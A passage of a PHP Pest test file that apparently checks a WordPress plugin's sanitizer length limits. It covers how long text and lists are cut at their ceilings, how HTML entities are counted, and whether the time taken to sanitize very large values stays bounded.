            expect(mb_strlen(html_entity_decode((string) $output, ENT_QUOTES | ENT_HTML5, 'UTF-8'), 'UTF-8'))->toBeLessThanOrEqual($class::MAX_LENGTH, $class)
                ->and($sanitizer->isOverLimit())->toBeTrue($class)
                ->and((new $class('ab', $args))->isOverLimit())->toBeFalse($class);
        }
        if ($sanitizer instanceof ArraySanitizer) {
            expect(count((new $class($list, $args))->run()))->toBeLessThanOrEqual($class::MAX_ITEMS, $class)
                ->and((new $class($list, $args))->isOverLimit())->toBeTrue($class)
                ->and((new $class([7], $args))->isOverLimit())->toBeFalse($class);
        }
    }
    $conditions = ['criteria' => 'all', 'conditions' => array_fill(0, 5000, ['name' => 'n', 'operator' => 'is', 'value' => 'v'])];
    expect(count((new SanitizeConditions($conditions))->run()['conditions']))->toBe(SanitizeConditions::MAX_ITEMS);
});

test('a value at the ceiling is read whole', function () {
    $plain = str_repeat('a&', 10000); // 20,000 characters, written as 60,000
    $written = glsr(Sanitizer::class)->sanitizeTextPlain($plain);
    expect($written)->toBe(str_repeat('a&amp;', 10000))
        ->and(glsr(Sanitizer::class)->sanitizeTextPlain($plain.'b'))->toBe($written) // one over
        ->and(glsr(Sanitizer::class)->sanitizeText(str_repeat("\u{E9}", 1000)))->toBe(str_repeat("\u{E9}", 1000))
        ->and(glsr(Sanitizer::class)->sanitizeText(str_repeat("\u{E9}", 1001)))->toBe(str_repeat("\u{E9}", 1000))
        ->and(glsr(Sanitizer::class)->sanitizeText(str_repeat('x', 1001), 'multiline'))->toBe(str_repeat('x', 1001)) // the multiline form reads 10,000
        ->and(mb_strlen(glsr(Sanitizer::class)->sanitizeText(str_repeat('x', 10001), 'multiline')))->toBe(10000)
        ->and(glsr(Sanitizer::class)->sanitizeText('&amp;'.str_repeat('x', 999)))->toBe('&'.str_repeat('x', 995)); // a reference is counted as typed
    $list = array_fill(0, 12, str_repeat('x', 1000));
    expect(glsr(Sanitizer::class)->sanitizeArrayString($list))->toHaveCount(10) // the list ends before the item that runs past 10,000
        ->and(glsr(Sanitizer::class)->sanitizeArrayString(array_fill(0, 600, 'x')))->toHaveCount(100)
        ->and(glsr(Sanitizer::class)->sanitizeArrayString([str_repeat('x', 1500)]))->toBe([str_repeat('x', 1000)]);
});

test('reading a value above the ceiling costs about the same at 1 MB and at 2 MB', function () {
    $timed = function (int $bytes): float {
        $value = str_repeat('&lt', (int) ($bytes / 3));
        $best = INF;
        foreach ([1, 2, 3] as $try) {
            $started = hrtime(true);
            glsr(Sanitizer::class)->sanitizeTextPlain($value);
            $best = min($best, (hrtime(true) - $started) / 1e6);
        }
        return $best;
    };
    $one = $timed(1048576);
    $two = $timed(2097152);
    expect($two)->toBeLessThan(500.0) // milliseconds
        ->and($two / max($one, 1.0))->toBeLessThan(2.5);
});

test('every shipped setting default is within its key\'s ceiling', function () {
    foreach (glsr()->settings() as $path => $setting) {
        expect(glsr(Sanitizer::class)->isOverLimit($setting['default'], (string) $setting['sanitizer']))->toBeFalse($path);
    }
    expect(glsr(Sanitizer::class)->maxLength('text'))->toBe(1000)
        ->and(glsr(Sanitizer::class)->maxLength('text:multiline'))->toBe(10000)
        ->and(glsr(Sanitizer::class)->maxLength('text-html:a'))->toBe(20000)
        ->and(glsr(Sanitizer::class)->maxLength('array-string'))->toBe(0)
        ->and(glsr(Sanitizer::class)->maxLength('no-such-key'))->toBe(20000)
        ->and(glsr(Sanitizer::class)->isOverLimit(str_repeat('x', 1001), 'text'))->toBeTrue()
        ->and(glsr(Sanitizer::class)->isOverLimit(array_fill(0, 501, 'x'), 'array-string'))->toBeTrue()
        ->and(glsr(Sanitizer::class)->isOverLimit(['x'], 'array-string'))->toBeFalse();
});
